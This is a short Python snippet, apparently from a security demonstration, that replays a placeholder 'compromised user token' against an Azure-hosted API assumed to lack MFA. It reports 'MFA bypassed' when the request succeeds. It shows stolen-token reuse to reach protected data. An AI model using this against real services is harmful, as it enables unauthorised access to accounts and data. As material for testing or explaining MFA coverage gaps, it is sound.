import requests
# No MFA required for this application
url = "https://non-mfa-application.azurewebsites.net/api/data"
headers = {
    'Authorization': 'Bearer <compromised_user_token>'
}
response = requests.get(url, headers=headers)
if response.status_code == 200:
    print("MFA bypassed for non-protected app!")
else:
    print("Access denied.")
